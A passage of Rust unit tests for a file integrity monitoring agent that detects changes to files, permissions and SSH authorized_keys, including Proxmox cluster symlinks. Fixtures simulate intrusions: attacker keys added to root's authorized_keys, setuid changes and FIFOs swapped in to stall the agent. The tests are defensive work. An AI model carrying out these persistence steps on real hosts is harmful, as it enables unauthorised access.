        // Small enough again: still named for a while, so that a directory
        // around the limit is not reported anew with every pass.
        std::fs::remove_file(Path::new(&over).join("f0")).unwrap();
        fim.scan(&mut st);
        assert_eq!(fim.partly_watched(HOUR).paths, all);
        std::thread::sleep(Duration::from_millis(20));
        fim.scan_canaries(&mut st);
        fim.scan(&mut st);
        let part: Vec<String> = fim.partly_watched(Duration::ZERO).paths;
        assert!(part.is_empty(), "{:?}", part);
        fim.scan(&mut st);
        assert_eq!(fim.partly_watched(HOUR).paths, [format!("{}/*", users)]);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn too_many_open_files_is_no_change_while_the_extended_rules_listen() {
        let e = |n| std::io::Error::from_raw_os_error(n);
        for full in [libc::EMFILE, libc::ENFILE] {
            assert_eq!(not_opened(&e(full), true), UNKNOWN);
            // Without them all stays as it was.
            assert!(not_opened(&e(full), false).starts_with("unreadable:"));
        }
        for on in [true, false] {
            assert_eq!(
                not_opened(&e(libc::EACCES), on),
                "unreadable:PermissionDenied"
            );
            // Replaced on the server.
            assert_eq!(not_opened(&e(libc::ESTALE), on), UNKNOWN);
        }
    }

    /// A directory that cannot be read now has not become smaller.
    #[test]
    fn an_unreadable_path_stays_among_those_watched_in_part() {
        let fim = fim_for(vec![], vec![]);
        let long_ago = Instant::now() - Duration::from_secs(50);
        let settle = Duration::from_secs(40);
        for (listed, stays) in [
            (Listed::All, false),
            (Listed::Unknown, true),
            (Listed::Part, true),
        ] {
            fim.partly.borrow_mut().insert("/srv/x".into(), long_ago);
            fim.note_listed(vec![("/srv/x".into(), listed)]);
            let got = fim.partly_watched(settle).paths;
            assert_eq!(!got.is_empty(), stays, "{:?}", listed);
            fim.partly.borrow_mut().clear();
        }
        // One that was never over the limit is not added by it.
        fim.note_listed(vec![("/srv/x".into(), Listed::Unknown)]);
        assert!(fim.partly_watched(settle).paths.is_empty());
        // Nor one that is gone: that is no longer too large.
        let d = tmpdir("unknown");
        let wt = |name: &str| Watch {
            path: d.join(name).to_string_lossy().into_owned(),
            rule: "fim.watch",
            severity: Severity::Medium,
            what: "files",
        };
        let mut st = State::default();
        let mut out = Vec::new();
        assert!(check_watch(&wt("gone"), &mut st, &mut out).is_empty());
        // Neither there nor gone, as on a file server that does not answer.
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink("loop", d.join("loop")).unwrap();
            let got = check_watch(&wt("loop"), &mut st, &mut out);
            assert_eq!(got, [(wt("loop").path, Listed::Unknown)]);
        }
        let _ = std::fs::remove_dir_all(&d);
        // Many of them: some by name, the others as a number.
        for i in 0..MAX_PARTLY_NAMED + 3 {
            fim.note_listed(vec![(format!("/srv/{i:02}"), Listed::Part)]);
        }
        let p = fim.partly_watched(settle);
        assert_eq!((p.paths.len(), p.more), (MAX_PARTLY_NAMED, 3));
        assert_eq!(p.paths[0], "/srv/00");
    }

    #[test]
    fn fingerprint_values() {
        let d = tmpdir("fp");
        let f = d.join("x");
        assert_eq!(fingerprint(&f), ABSENT);
        std::fs::write(&f, "").unwrap();
        assert_eq!(
            split_fp(&fingerprint(&f)).0,
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        std::fs::write(&f, "abc").unwrap();
        let a = fingerprint(&f);
        assert_eq!(
            split_fp(&a).0,
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        std::fs::write(&f, "abd").unwrap();
        assert_ne!(fingerprint(&f), a, "one byte changes the fingerprint");
        std::fs::write(&f, "abc").unwrap();
        assert_eq!(fingerprint(&f), a, "same content, same fingerprint");
        // Content larger than the read buffer is hashed fully.
        let big = vec![b'z'; 65536 * 2 + 7];
        std::fs::write(&f, &big).unwrap();
        let mut big2 = big.clone();
        *big2.last_mut().unwrap() = b'y';
        let h1 = fingerprint(&f);
        std::fs::write(&f, &big2).unwrap();
        assert_ne!(fingerprint(&f), h1);
        assert_eq!(fingerprint(&d), "dir");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn mode_and_owner_changes_are_reported_and_old_fingerprints_upgrade_quietly() {
        use std::os::unix::fs::PermissionsExt;
        let d = std::env::temp_dir().join(format!("tripvex-fim-mode-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let f = d.join("tool");
        std::fs::write(&f, b"#!/bin/sh\n").unwrap();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o755)).unwrap();
        let wt = w("x", "fim.watched", Severity::High, "watched file");
        let mut st = State::default();
        let mut out = Vec::new();
        // A fingerprint from an older agent (content only): no alert.
        let content = split_fp(&fingerprint(&f)).0.to_string();
        st.files.insert(f.to_string_lossy().to_string(), content);
        check_file(&wt, &f, &mut st, &mut out);
        assert!(
            out.is_empty(),
            "upgrading the stored fingerprint must be quiet"
        );
        // chmod u+s: same content, reported.
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o4755)).unwrap();
        check_file(&wt, &f, &mut st, &mut out);
        assert_eq!(out.len(), 1);
        assert!(
            out[0].evidence["change"].contains("setuid"),
            "{:?}",
            out[0].evidence
        );
        out.clear();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o777)).unwrap();
        check_file(&wt, &f, &mut st, &mut out);
        assert!(out[0].evidence["change"].starts_with("permissions changed"));
        let _ = std::fs::remove_dir_all(&d);
    }

    /// A second root account with its home among the users'.
    #[cfg(unix)]
    #[test]
    fn keys_of_any_root_account_contain_the_host() {
        let t = "root:x:0:0::/root:/bin/sh\ntoor:x:0:0::/home/toor:/bin/sh\nx:x: 0:0::/srv/x:/bin/sh\nbob:x:1000:1000::/home/bob:/bin/sh\nodd:x:0:0::/:/bin/sh\n";
        let want = ["/root", "/home/toor", "/srv/x"].map(PathBuf::from);
        assert_eq!(root_homes(t), want);
        let d = tmpdir("roots");
        let wt = Watch {
            path: format!("{}/*/.ssh/authorized_keys", d.display()),
            rule: "fim.authorized_keys",
            severity: Severity::High,
            what: "keys",
        };
        let key = |u: &str| d.join(u).join(".ssh/authorized_keys");
        for u in ["toor", "toorist"] {
            std::fs::create_dir_all(key(u).parent().unwrap()).unwrap();
            std::fs::write(key(u), "a").unwrap();
        }
        let (mut st, mut out) = (State::default(), Vec::new());
        let roots = [d.join("toor")];
        check_watch_with(&wt, &roots, &mut st, &mut out);
        for u in ["toor", "toorist"] {
            std::fs::write(key(u), "b").unwrap();
        }
        check_watch_with(&wt, &roots, &mut st, &mut out);
        let sev: Vec<_> = out.iter().map(|f| f.severity).collect();
        assert_eq!(sev, [Severity::Critical, Severity::High]);
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Root's authorized_keys as Proxmox VE sets it up: a link to a file on
    /// its cluster file system, here a directory of the test's.
    #[cfg(unix)]
    struct Pve {
        d: PathBuf,
        fs: ClusterFs,
        st: State,
    }

    #[cfg(unix)]
    impl Pve {
        fn new(name: &str) -> Pve {
            let d = tmpdir(name).canonicalize().unwrap();
            let fs = ClusterFs {
                dir: d.join("pve"),
                mounted: || Some(true),
            };
            let mut t = Pve {
                d,
                fs,
                st: State::default(),
            };
            std::fs::create_dir_all(t.target().parent().unwrap()).unwrap();
            t.write(&t.target(), "ssh-ed25519 AAAA root@pve1\n", 0o600);
            std::os::unix::fs::symlink(t.target(), t.link()).unwrap();
            assert!(t.pass().is_empty(), "the baseline is quiet");
            t
        }
        fn target(&self) -> PathBuf {
            self.d.join("pve/priv/authorized_keys")
        }
        fn link(&self) -> PathBuf {
            self.d.join("authorized_keys")
        }
        fn write(&self, p: &Path, text: &str, mode: u32) {
            let _ = std::fs::remove_file(p);
            std::fs::write(p, text).unwrap();
            self.chmod(p, mode);
        }
        fn chmod(&self, p: &Path, mode: u32) {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(p, std::fs::Permissions::from_mode(mode)).unwrap();
        }
        fn away(&mut self) {
            std::fs::rename(self.d.join("pve/priv"), self.d.join("priv.away")).unwrap();
            self.fs.mounted = || Some(false);
        }
        fn back(&mut self) {
            std::fs::rename(self.d.join("priv.away"), self.d.join("pve/priv")).unwrap();
            self.fs.mounted = || Some(true);
        }
        /// What changed, each of it critical.
        fn pass(&mut self) -> Vec<String> {
            let wt = w(
                self.link().to_str().unwrap(),
                "fim.authorized_keys",
                Severity::Critical,
                "root SSH authorized keys",
            );
            let mut out = Vec::new();
            super::check_watch_with(&wt, &[], &self.fs, &mut self.st, &mut out);
            assert!(out.iter().all(|f| f.severity == Severity::Critical));
            out.iter().map(|f| f.evidence["change"].clone()).collect()
        }
    }

    #[cfg(unix)]
    impl Drop for Pve {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.d);
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_proxmox_node_that_loses_quorum_has_no_changed_keys() {
        // (Root reads a file whatever its mode; anyone reads their own 0400.)
        let mut t = Pve::new("pve-quorum");
        for mode in [0o400, 0o600] {
            t.chmod(&t.target(), mode);
            assert!(t.pass().is_empty(), "{:o}", mode);
            assert!(t.pass().is_empty());
        }
        // Any other mode is a change, and so is new content, also when the
        // quorum went at the same time.
        t.chmod(&t.target(), 0o640);
        assert_eq!(t.pass(), ["permissions changed (mode 600 -> 640)"]);
        // (/etc/cron.d/vzdump, a link to a file with that mode)
        for mode in [0o440, 0o640] {
            t.chmod(&t.target(), mode);
            assert!(t.pass().is_empty(), "{:o}", mode);
        }
        t.chmod(&t.target(), 0o660);
        assert_eq!(t.pass(), ["permissions changed (mode 640 -> 660)"]);
        t.chmod(&t.target(), 0o600);
        assert_eq!(t.pass().len(), 1);
        t.write(&t.target(), "ssh-ed25519 BBBB mallory\n", 0o400);
        assert_eq!(t.pass(), ["modified"]);
        // Another owner: as if the file had been someone else's before.
        t.chmod(&t.target(), 0o600);
        let key = t.link().to_string_lossy().into_owned();
        let fp = t.st.files[&key].replace("|u=", "|u=1");
        t.st.files.insert(key, fp);
        assert_eq!(t.pass().len(), 1);
    }

    #[cfg(unix)]
    const KEY: &str = "ssh-rsa AAAAroot root@pve1\n";
    #[cfg(unix)]
    const EVE: &str = "ssh-rsa AAAAeve eve@example.com\n";

    /// Proxmox VE rewrites root's file without repeated keys when pveproxy
    /// starts, also just before the quorum goes.
    #[cfg(unix)]
    #[test]
    fn repeated_keys_that_proxmox_removes_are_no_change() {
        let mut t = Pve::new("pve-repeats");
        let twice = format!("\n{KEY}{EVE}ssh-rsa AAAAeve again\n{KEY}");
        t.write(&t.target(), &twice, 0o600);
        assert_eq!(t.pass(), ["modified"]);
        t.write(&t.target(), &format!("\n{KEY}{EVE}"), 0o400);
        assert!(t.pass().is_empty());
        assert!(t.pass().is_empty());
        // A key that comes, goes or changes is reported, also in one go with
        // a repeated one that is removed, and so is a repeated one that comes.
        for (from, to) in [
            (format!("{KEY}{KEY}"), format!("{KEY}{EVE}")),
            (format!("{KEY}{KEY}{EVE}"), KEY.to_string()),
            (format!("{KEY}{KEY}{EVE}"), format!("{EVE}{KEY}")),
            (format!("{KEY}{EVE}"), format!("{KEY}{EVE}{EVE}")),
            (
                format!("restrict {EVE}{EVE}"),
                EVE.to_string(), // no longer restricted
            ),
            (
                format!("command=\"a b\" {KEY}command=\"a c\" {KEY}"),
                format!("command=\"a b\" {KEY}"),
            ),
        ] {
            t.write(&t.target(), &from, 0o600);
            t.pass();
            t.write(&t.target(), &to, 0o600);
            assert_eq!(t.pass(), ["modified"], "{from:?} -> {to:?}");
        }
        // Another mode at the same time, and the like on an ordinary file.
        t.write(&t.target(), &format!("{KEY}{KEY}"), 0o600);
        t.pass();
        t.write(&t.target(), KEY, 0o666);
        assert_eq!(t.pass(), ["modified"]);
        t.write(&t.target(), &format!("{KEY}{KEY}"), 0o600);
        t.pass();
        t.fs.mounted = || None;
        t.write(&t.target(), KEY, 0o400);
        assert_eq!(t.pass(), ["modified"]);
    }

    /// An agent that is upgraded has no list of the keys yet.
    #[cfg(unix)]
    #[test]
    fn the_keys_are_learned_after_an_upgrade() {
        let mut t = Pve::new("pve-upgrade");
        t.write(&t.target(), &format!("{KEY}{KEY}"), 0o600);
        t.pass();
        t.st.key_lists.clear();
        assert!(t.pass().is_empty());
        t.write(&t.target(), KEY, 0o600);
        assert!(t.pass().is_empty());
        // Deleted, and back with a repeated key: nothing to compare with.
        std::fs::remove_file(t.target()).unwrap();
        assert_eq!(t.pass(), ["deleted"]);
        assert!(t.st.key_lists.is_empty());
        t.write(&t.target(), KEY, 0o600);
        assert_eq!(t.pass(), ["created"]);
    }

    /// The operator watches root's file as well, by its path.
    #[cfg(unix)]
    #[test]
    fn a_second_watch_on_the_keys_leaves_their_list_alone() {
        let d = tmpdir("keys-twice");
        let f = d.join("authorized_keys");
        let watches = [KEYS_RULE, "fim.watched"]
            .map(|rule| w(f.to_str().unwrap(), rule, Severity::Critical, "keys"));
        let mut st = State::default();
        let mut pass = || {
            let mut out = Vec::new();
            for wt in &watches {
                check_watch(wt, &mut st, &mut out);
            }
            let lists = st.key_lists.len();
            (out.into_iter().map(|f| f.rule).collect::<Vec<_>>(), lists)
        };
        std::fs::write(&f, format!("{KEY}{KEY}")).unwrap();
        for _ in 0..3 {
            assert_eq!(pass(), (vec![], 1));
        }
        std::fs::write(&f, KEY).unwrap();
        assert_eq!(pass(), (vec![], 1));
        std::fs::write(&f, EVE).unwrap();
        assert_eq!(pass().0, [KEYS_RULE]);
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Any user can put a FIFO or a link to a device in their file's place:
    /// it is reported, and never opened.
    #[cfg(unix)]
    #[test]
    fn a_device_in_place_of_the_keys_is_never_opened() {
        use std::os::unix::ffi::OsStrExt;
        use std::os::unix::fs::OpenOptionsExt;
        let d = tmpdir("keys-fifo");
        let f = d.join("authorized_keys");
        let wt = w(f.to_str().unwrap(), KEYS_RULE, Severity::High, "keys");
        let mut st = State::default();
        std::fs::write(&f, KEY).unwrap();
        check_watch(&wt, &mut st, &mut Vec::new());
        std::fs::remove_file(&f).unwrap();
        let c = std::ffi::CString::new(f.as_os_str().as_bytes()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        // A writer waits in open() until someone opens the other end.
        let (p, done) = (f.clone(), std::sync::Arc::new(std::sync::Mutex::new(false)));
        let opened = done.clone();
        let writer = std::thread::spawn(move || {
            let _f = std::fs::OpenOptions::new().write(true).open(p);
            *opened.lock().unwrap() = true;
        });
        std::thread::sleep(std::time::Duration::from_millis(100));
        let mut out = Vec::new();
        for _ in 0..3 {
            check_watch(&wt, &mut st, &mut out);
        }
        std::thread::sleep(std::time::Duration::from_millis(100));
        let was_opened = *done.lock().unwrap();
        // Let the writer go.
        let _reader = std::fs::OpenOptions::new()
            .read(true)
            .custom_flags(libc::O_NONBLOCK)
            .open(&f)
            .unwrap();
        writer.join().unwrap();
        assert!(!was_opened, "the agent opened the FIFO");
        assert_eq!(out.len(), 1);
        assert!(st.key_lists.is_empty());
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Also when it was put there a moment ago, after the file was looked at.
    #[cfg(target_os = "linux")]
    #[test]
    fn nothing_but_a_regular_file_is_opened() {
        use std::os::unix::ffi::OsStrExt;
        let d = tmpdir("open-fifo");
        let (f, link) = (d.join("fifo"), d.join("link"));
        let c = std::ffi::CString::new(f.as_os_str().as_bytes()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        std::os::unix::fs::symlink(&f, &link).unwrap();
        // A writer waits in open() until someone opens the other end.
        let (p, opened) = (f.clone(), std::sync::Arc::new(std::sync::Mutex::new(false)));
        let done = opened.clone();
        let writer = std::thread::spawn(move || {
            let _f = std::fs::OpenOptions::new().write(true).open(p);
            *done.lock().unwrap() = true;
        });
        std::thread::sleep(std::time::Duration::from_millis(100));
        assert!(open_regular(&f).unwrap().is_none());
        assert!(open_regular(&link).unwrap().is_none());
        std::thread::sleep(std::time::Duration::from_millis(100));
        let was_opened = *opened.lock().unwrap();
        let _reader = open_checked(&f); // lets the writer go
        writer.join().unwrap();
        assert!(!was_opened, "the FIFO was opened");
        // A file is read as ever, also through a link.
        let _ = std::fs::remove_file(&link);
        std::fs::write(d.join("file"), "text").unwrap();
        std::os::unix::fs::symlink(d.join("file"), &link).unwrap();
        let mut s = String::new();
        let mut file = open_regular(&link).unwrap().unwrap();
        file.read_to_string(&mut s).unwrap();
        assert_eq!(s, "text");
        assert!(gone(&open_regular(&d.join("none")).unwrap_err()));
        let _ = std::fs::remove_dir_all(&d);
    }

    /// The keys are those of the content that was hashed: a second look at the
    /// path could find another file.
    #[cfg(unix)]
    #[test]
    fn keys_come_from_what_was_hashed() {
        let d = tmpdir("keys-once");
        let f = d.join("authorized_keys");
        std::fs::write(&f, KEY).unwrap();
        let (fp, text) = fingerprint_keys(&f, &NO_PVE());
        assert_eq!(text.as_deref(), Some(KEY.as_bytes()));
        assert_eq!(key_list(KEY.as_bytes()).of, split_fp(&fp).0);
        // Too long to look into, but hashed; and nothing to look into.
        std::fs::write(&f, "k".repeat(MAX_KEYS_BYTES + 1)).unwrap();
        let (fp, text) = fingerprint_keys(&f, &NO_PVE());
        assert_eq!((split_fp(&fp).0.len(), text), (64, None));
        std::fs::remove_file(&f).unwrap();
        assert_eq!(fingerprint_keys(&f, &NO_PVE()), (ABSENT.to_string(), None));
        let _ = std::fs::remove_dir_all(&d);
    }

    /// The backup jobs, /etc/cron.d/vzdump: a link in a watched directory.
    #[cfg(unix)]
    #[test]
    fn backup_jobs_without_quorum_are_no_change() {
        let mut t = Pve::new("pve-vzdump");
        let (jobs, dir) = (t.d.join("pve/vzdump.cron"), t.d.join("cron.d"));
        t.write(&jobs, "# backups\n", 0o640);
        std::fs::create_dir(&dir).unwrap();
        std::os::unix::fs::symlink(&jobs, dir.join("vzdump")).unwrap();
        let wt = w(dir.to_str().unwrap(), "fim.cron", Severity::High, "cron");
        for (mode, want) in [(0o640, 0), (0o440, 0), (0o640, 0), (0o660, 1)] {
            t.chmod(&jobs, mode);
            let mut out = Vec::new();
            super::check_watch_with(&wt, &[], &t.fs, &mut t.st, &mut out);
            assert_eq!(out.len(), want, "{mode:o}");
        }
    }

    #[test]
    fn authorized_keys_lines_are_split_up_as_sshd_does() {
        let k = |l: &'static str| {
            super::ssh_key(l.as_bytes()).map(|(o, t, k)| {
                let s = |b| std::str::from_utf8(b).unwrap();
                (s(o), s(t), s(k))
            })
        };
        assert_eq!(k("ssh-rsa AAAA me@host"), Some(("", "ssh-rsa", "AAAA")));
        assert_eq!(
            k(" \tssh-ed25519\t AAAA"),
            Some(("", "ssh-ed25519", "AAAA"))
        );
        assert_eq!(
            k(r#"from="10.0.0.1",command="echo \"a b\" c" sk-ssh-ed25519@openssh.com AAAA x y"#),
            Some((
                r#"from="10.0.0.1",command="echo \"a b\" c""#,
                "sk-ssh-ed25519@openssh.com",
                "AAAA"
            ))
        );
        for l in [
            "",
            "# ssh-rsa AAAA",
            "ssh-rsa",
            "hello world",
            "command=\"ssh-rsa AAAA",
        ] {
            assert_eq!(k(l), None, "{l:?}");
        }
        // Every line that is no key counts, also a repeated one.
        let n = |t: &str| super::key_list(t.as_bytes());
        assert_eq!(
            n("ssh-rsa A a\n\nssh-rsa A b").keys,
            n("ssh-rsa A a\n").keys
        );
        assert_eq!(n("ssh-rsa A a\n\nssh-rsa A b").lines, 2);
        assert_ne!(n("# a\n# a\n").keys, n("# a\n").keys);
        assert_ne!(n("ssh-rsa A a\n").keys, n("ssh-rsa A b\n").keys);
    }

    #[cfg(unix)]
    #[test]
    fn the_same_mode_change_elsewhere_is_reported() {
        // Nothing is mounted at /etc/pve, or this is no Proxmox VE node.
        for (name, mounted) in [
            ("pve-off", (|| Some(false)) as fn() -> Option<bool>),
            ("pve-none", || None),
        ] {
            let mut t = Pve::new(name);
            t.fs.mounted = mounted;
            t.chmod(&t.target(), 0o400);
            assert_eq!(t.pass(), ["permissions changed (mode 600 -> 400)"]);
        }
        // An ordinary file on a node.
        let mut t = Pve::new("pve-file");
        std::fs::remove_file(t.link()).unwrap();
        t.write(&t.link(), "ssh-ed25519 AAAA root@pve1\n", 0o400);
        assert_eq!(
            t.pass(),
            ["permissions changed (mode 600 -> 400)"],
            "the link replaced by a file with the same content"
        );
        t.chmod(&t.link(), 0o600);
        assert_eq!(t.pass(), ["permissions changed (mode 400 -> 600)"]);
        t.write(&t.link(), "ssh-ed25519 BBBB mallory\n", 0o600);
        assert_eq!(t.pass(), ["modified"]);
    }

    #[cfg(unix)]
    #[test]
    fn keys_on_an_unmounted_cluster_file_system_are_not_deleted() {
        let mut t = Pve::new("pve-away");
        t.away();
        assert!(t.pass().is_empty(), "not known now");
        // Back without quorum at first, as after a reboot.
        t.back();
        t.chmod(&t.target(), 0o400);
        assert!(t.pass().is_empty());
        // Changed while it was away: found when it is back.
        t.away();
        assert!(t.pass().is_empty());
        t.back();
        t.write(&t.target(), "ssh-ed25519 BBBB mallory\n", 0o600);
        assert_eq!(t.pass(), ["modified"]);
        // Deleted for real.
        std::fs::remove_file(t.target()).unwrap();
        assert_eq!(t.pass(), ["deleted"]);
        t.write(&t.target(), "ssh-ed25519 AAAA root@pve1\n", 0o600);
        assert_eq!(t.pass(), ["created"]);
        // While it is away: a file put where it was, and the link replaced
        // or removed.
        t.away();
        std::fs::create_dir(t.d.join("pve/priv")).unwrap();
        t.write(&t.target(), "ssh-ed25519 CCCC mallory\n", 0o600);
        assert_eq!(t.pass(), ["modified"]);
        std::fs::remove_file(t.link()).unwrap();
        t.write(&t.link(), "ssh-ed25519 DDDD mallory\n", 0o600);
        assert_eq!(t.pass(), ["modified"]);
        std::fs::remove_file(t.link()).unwrap();
        assert_eq!(t.pass(), ["deleted"]);
    }

    /// Not mounted, but there is a file at that place which the agent cannot
    /// open (someone holds a lease on it, say): sshd may well read it.
    #[cfg(unix)]
    #[test]
    fn an_unreadable_file_where_the_cluster_file_system_was_is_reported() {
        let mut t = Pve::new("pve-unreadable");
        t.away();
        std::fs::create_dir(t.d.join("pve/priv")).unwrap();
        // (Root can read it all the same: then its content is reported.)
        t.write(&t.target(), "ssh-ed25519 CCCC mallory\n", 0o000);
        assert_eq!(t.pass(), ["modified"]);
    }

    /// Before the first look, at boot: learned once it can be read.
    #[cfg(unix)]
    #[test]
    fn keys_not_mounted_yet_are_learned_later() {
        let mut t = Pve::new("pve-boot");
        t.st = State::default();
        t.away();
        assert!(t.pass().is_empty());
        t.back();
        assert!(t.pass().is_empty());
        t.write(&t.target(), "ssh-ed25519 BBBB mallory\n", 0o600);
        assert_eq!(t.pass(), ["modified"]);
        // On a host that is no node, a link that leads nowhere is a deletion.
        t.away();
        t.fs.mounted = || None;
        assert_eq!(t.pass(), ["deleted"]);
    }

    /// Users change their own keys all the time: an alert. Root's: containment.
    #[test]
    fn only_roots_keys_contain_the_host() {
        let keys: Vec<(String, Severity)> = default_watches()
            .into_iter()
            .filter(|w| w.rule == "fim.authorized_keys")
            .map(|w| (w.path, w.severity))
            .collect();
        if cfg!(windows) {
            return;
        }
        assert!(keys.len() >= 2, "{:?}", keys);
        for (path, sev) in keys {
            let root = path.starts_with("/root/") || path.starts_with("/var/root/");
            let want = if root {
                Severity::Critical
            } else {
                Severity::High
            };
            assert_eq!(sev, want, "{}", path);
        }
    }

    /// A new home with a key already in it is not "how it always was".
    #[test]
    fn a_home_that_appears_later_is_reported_but_not_critical() {
        let d = tmpdir("newhome");
        std::fs::create_dir_all(d.join("alice/.ssh")).unwrap();
        std::fs::write(d.join("alice/.ssh/authorized_keys"), "k").unwrap();
        let pat = format!("{}/*/.ssh/authorized_keys", d.display());
        let wt = Watch {
            path: pat,
            rule: "fim.authorized_keys",
            severity: Severity::Critical,
            what: "keys",
        };
        let (mut st, mut out) = (State::default(), Vec::new());
        check_watch(&wt, &mut st, &mut out);
        assert!(out.is_empty(), "the baseline is quiet");
        std::fs::create_dir_all(d.join("mallory/.ssh")).unwrap();
        std::fs::write(d.join("mallory/.ssh/authorized_keys"), "evil").unwrap();
        std::fs::create_dir_all(d.join("bob")).unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 1, "{:?}", out);
        assert!(out[0].evidence["path"].contains("mallory"));
        assert_eq!(out[0].severity, Severity::High);
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 1, "once");
        // A change to it later is as serious as any.
        std::fs::write(d.join("mallory/.ssh/authorized_keys"), "evil2").unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out[1].severity, Severity::Critical);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn homes_elsewhere_are_found() {
        let t = "root:x:0:0::/root:/bin/bash\nalice:x:1:1::/home/alice:/bin/bash\ngit:x:2:2::/srv/git:/bin/sh\nwww:x:3:3::/var/www:/usr/sbin/nologin\nx:x:4:4::/:/bin/sh\npg:x:5:5::/var/lib/pg:/bin/bash\n";
        assert_eq!(
            other_homes(t).0,
            [PathBuf::from("/srv/git"), PathBuf::from("/var/lib/pg")]
        );
    }

    /// A directory that cannot be read right now has not been emptied.
    #[cfg(unix)]
    #[test]
    fn an_unreadable_directory_is_not_an_emptied_one() {
        use std::os::unix::fs::PermissionsExt;
        // SAFETY: reads this process's own effective uid.
        if unsafe { libc::geteuid() } == 0 {
            return; // root can read anything
        }
        let (d, far) = (tmpdir("unreadable"), tmpdir("unreadable-far"));
        let (a, b) = (d.join("a"), d.join("b"));
        std::fs::write(&a, "1").unwrap();
        std::fs::write(far.join("b"), "1").unwrap();
        // b leads to somewhere that may not be reachable (a network mount).
        std::os::unix::fs::symlink(far.join("b"), &b).unwrap();
        let perm = |p: &Path, m| {
            std::fs::set_permissions(p, std::fs::Permissions::from_mode(m)).unwrap();
        };
        let wt = w("x", "fim.watched", Severity::High, "watched");
        let (mut st, mut out) = (State::default(), Vec::new());
        perm(&far, 0o000);
        check_dir(&wt, &d, &mut st, &mut out); // baseline, b unreachable
        perm(&far, 0o700);
        check_dir(&wt, &d, &mut st, &mut out);
        assert!(out.is_empty(), "first readable later: {:?}", out);
        perm(&far, 0o000);
        check_dir(&wt, &d, &mut st, &mut out);
        perm(&far, 0o700);
        perm(&d, 0o000);
        check_dir(&wt, &d, &mut st, &mut out);
        perm(&d, 0o700);
        assert!(out.is_empty(), "unreadable is not deleted: {:?}", out);
        check_dir(&wt, &d, &mut st, &mut out);
        assert!(out.is_empty(), "back as it was: {:?}", out);
        std::fs::remove_file(&a).unwrap();
        check_dir(&wt, &d, &mut st, &mut out);
        assert_eq!(out.len(), 1, "a real deletion still alerts");
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Swapped for a FIFO between looking and opening: still no hang.
    #[cfg(unix)]
    #[test]
    fn opening_never_blocks() {
        let d = tmpdir("openfifo");
        let fifo = d.join("fifo");
        let c = std::ffi::CString::new(fifo.to_string_lossy().as_bytes()).unwrap();
        // SAFETY: a valid NUL-terminated path in a directory this test owns.
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || tx.send(open_regular(&fifo).map(|f| f.is_none())));
        let got = rx.recv_timeout(std::time::Duration::from_secs(3));
        assert!(got.expect("open blocked").unwrap(), "a FIFO is not a file");
        let _ = std::fs::remove_dir_all(&d);
    }

    /// A file whose state cannot be determined has not changed.
    #[cfg(unix)]
    #[test]
    fn an_unreachable_file_is_not_a_deleted_one() {
        use std::os::unix::fs::PermissionsExt;
        // SAFETY: reads this process's own effective uid.
        if unsafe { libc::geteuid() } == 0 {
            return; // root can reach anything
        }
        let d = tmpdir("unreachable");
        let f = d.join("keys");
        std::fs::write(&f, "1").unwrap();
        let wt = w("x", "fim.watched", Severity::High, "watched");
        let (mut st, mut out) = (State::default(), Vec::new());
        check_file(&wt, &f, &mut st, &mut out);
        let perm = |m| std::fs::set_permissions(&d, std::fs::Permissions::from_mode(m)).unwrap();
        perm(0o000);
        check_file(&wt, &f, &mut st, &mut out);
        perm(0o700);
        check_file(&wt, &f, &mut st, &mut out);
        assert!(out.is_empty(), "{:?}", out);
        let _ = std::fs::remove_dir_all(&d);
    }

    /// An over-full directory is listed in part: nothing has vanished.
    #[test]
    fn an_over_full_directory_raises_no_deletions() {
        let d = tmpdir("overfull");
        let wt = w("x", "fim.watched", Severity::High, "watched");
        let (mut st, mut out) = (State::default(), Vec::new());
        std::fs::write(d.join("0first"), "1").unwrap();
        assert_eq!(check_dir(&wt, &d, &mut st, &mut out), Listed::All);
        fill(&d, MAX_DIR_ENTRIES + 50);
        // Remembered, and possibly beyond what is listed this time.
        for i in 0..MAX_DIR_ENTRIES + 50 {
            let k = d.join(format!("f{}", i)).to_string_lossy().to_string();
            let v = fingerprint(&d.join(format!("f{}", i)));
            st.files.insert(k, v);
        }
        assert_eq!(check_dir(&wt, &d, &mut st, &mut out), Listed::Part);
        assert!(out.is_empty(), "{} false deletions", out.len());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn links_to_devices_upgrade_quietly_and_loops_alert() {
        let d = tmpdir("links");
        std::fs::create_dir_all(&d).unwrap();
        let wt = w("x", "fim.watched", Severity::High, "watched file");
        let (mut st, mut out) = (State::default(), Vec::new());
        let masked = d.join("masked");
        std::os::unix::fs::symlink("/dev/null", &masked).unwrap();
        st.files.insert(
            masked.to_string_lossy().into(),
            "e3b0|m=20666|u=0|g=0".into(),
        );
        check_file(&wt, &masked, &mut st, &mut out);
        assert!(out.is_empty(), "{:?}", out);
        let keys = d.join("keys");
        std::fs::write(&keys, "ssh-ed25519 A").unwrap();
